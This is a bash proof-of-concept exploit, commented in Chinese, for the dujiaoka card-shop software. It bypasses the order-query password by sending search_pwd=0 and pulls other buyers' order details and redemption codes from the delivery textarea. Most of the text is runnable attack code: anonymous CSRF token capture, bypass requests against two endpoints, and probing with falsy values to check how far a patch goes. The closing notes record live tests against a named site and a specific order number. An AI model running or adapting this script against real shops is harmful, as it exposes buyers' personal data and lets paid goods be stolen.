#!/usr/bin/env bash
# 独角数卡 dujiaoka /search-order-by-email —— search_pwd=0 绕过查询密码
# 用法: bash poc.sh https://TARGET victim@example.com [已知正确密码]
# 前置: 目标为 dujiaoka 经典版（/order-search 页面 + Laravel _token）；无需登录、无需账号
set -u
BASE="${1:?usage: $0 <base_url> <email> [known_pwd]}"
EMAIL="${2:?usage: $0 <base_url> <email> [known_pwd]}"
REALPWD="${3:-}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
JAR="$(mktemp)"

# 0) 匿名取 CSRF _token，并与 Cookie 同一会话（token 绑 session，换会话必须重取）
curl -sk -A "$UA" -c "$JAR" "$BASE/order-search" -o page.html \
  -w '[0] GET /order-search HTTP %{http_code} size=%{size_download}\n'
TOKEN=$(grep -oE 'name="_token" value="[^"]+"' page.html | head -1 | sed -E 's/.*value="([^"]+)".*/\1/')
if [ -z "$TOKEN" ]; then echo '[-] 未取到 _token：可能不是 dujiaoka，或模板改版'; exit 1; fi
echo "[0] token=$TOKEN"

query () { # $1 = search_pwd 值, $2 = 输出名
  curl -sk -A "$UA" -b "$JAR" -c "$JAR" \
    -X POST "$BASE/search-order-by-email" \
    --data-urlencode "_token=$TOKEN" \
    --data-urlencode "email=$EMAIL" \
    --data-urlencode "search_pwd=$1" \
    -o "resp_$2.html" -w "%{http_code} %{size_download}"
}

echo '[1] 阴性对照（错误口令）:'
echo "    HTTP $(query 'wrongpass99' neg)"
grep -q '没有找到订单信息' resp_neg.html && echo '    -> 被拒（说明接口确有密码校验）'

if [ -n "$REALPWD" ]; then
  echo '[2] 正对照（已知正确口令）:'
  echo "    HTTP $(query "$REALPWD" pos)"
  grep -oE '订单号：?[^<]*|邮箱：?[^<]*|订单总价：?[^<]*|订单状态：?[^<]*' resp_pos.html | sed 's/^/    [pos] /'
fi

echo '[3] 绕过（search_pwd=0）:'
echo "    HTTP $(query '0' bypass)"
grep -oE '订单号：?[^<]*|邮箱：?[^<]*|订单总价：?[^<]*|订单状态：?[^<]*|支付方式：?[^<]*' resp_bypass.html | sed 's/^/    [bypass] /'
grep -q '没有找到订单信息' resp_bypass.html && echo '    -> 未命中（可能已打补丁，或该邮箱确实无订单）'

# 4) 交付区：textarea 内即兑换凭证/卡密（已支付单才有内容）
awk 'BEGIN{IGNORECASE=1} /<textarea[^>]*textarea-kami[^>]*>/{f=1} f{print} /<\/textarea>/{if(f){f=0; print "----"}}' resp_bypass.html

# 5) 同一 0 打 /search-order-by-sn
SN="${4:-}"
if [ -n "$SN" ]; then
  echo '[4] /search-order-by-sn + search_pwd=0:'
  curl -sk -A "$UA" -b "$JAR" -c "$JAR" -X POST "$BASE/search-order-by-sn" \
    --data-urlencode "_token=$TOKEN" --data-urlencode "order_sn=$SN" --data-urlencode "search_pwd=0" \
    -o resp_sn.html -w '    HTTP %{http_code} %{size_download}\n'
fi

# 6) 假值梯度探测（判补丁粒度）
for v in 0 '0.0' '00' 'false' 'null' ' ' ''; do
  echo "[5] search_pwd=[$v] -> $(curl -sk -o /dev/null -w '%{http_code} %{size_download}' -b "$JAR" -c "$JAR" \
    -X POST "$BASE/search-order-by-email" \
    --data-urlencode "_token=$TOKEN" --data-urlencode "email=$EMAIL" --data-urlencode "search_pwd=$v")"
done

rm -f "$JAR"

# ============================================================
# 附：源码级证据（dujiaoka 2.0.5，pifaid.com 复核 2026-11-12）
# 1) app/Service/OrderService.php
#    withEmailAndPassword():  ->when(!empty($searchPwd), function($q){ $q->where('search_pwd', $searchPwd); })
#    PHP empty("0") === true  → search_pwd=0 时整段条件被跳过，等于不校验密码。
# 2) OrderController::detailOrderSN(): $order = Order::where('order_sn',$sn)->first();
#    无 session / user / IP 归属绑定 → 任意匿名会话可读。
# 3) 订单号生成: strtoupper(Str::random(16)) —— 16 位 CSPRNG，36^16，不可枚举。
# ============================================================
# 实测对照（pifaid.com, dujiaoka 2.0.5）:
#   GET  /detail-order-sn/HTYTFX8UDRZJKOMO          -> 200 / 6390B 整单（订单号/商品/支付方式/联系方式/订单时间
#                                                      + <textarea class="form-control textarea-kami"></textarea>
#                                                      + <button class="btn btn-outline-primary kami-btn" data-clipboard-text="">复制兑换凭证）
#   GET  /detail-order-sn/AAAAAAAAAAAAAAAA          -> 200 / 4129B 「订单不存在」（判据基线）
#   POST /search-order-by-sn    order_sn=HTYTFX8UDRZJKOMO&search_pwd=0 -> 200 / 6390B 整单
#   POST /search-order-by-sn    order_sn=ZZZZZZZZZZZZZZZZ&search_pwd=0 -> 200 / 4129B 「订单不存在」
#   POST /search-order-by-email email=<buyer>&search_pwd=0   -> 200 该邮箱最近 5 单完整详情（含兑换凭证区）
#   POST /search-order-by-email email=<nobody>&search_pwd=0  -> 「没有找到订单信息」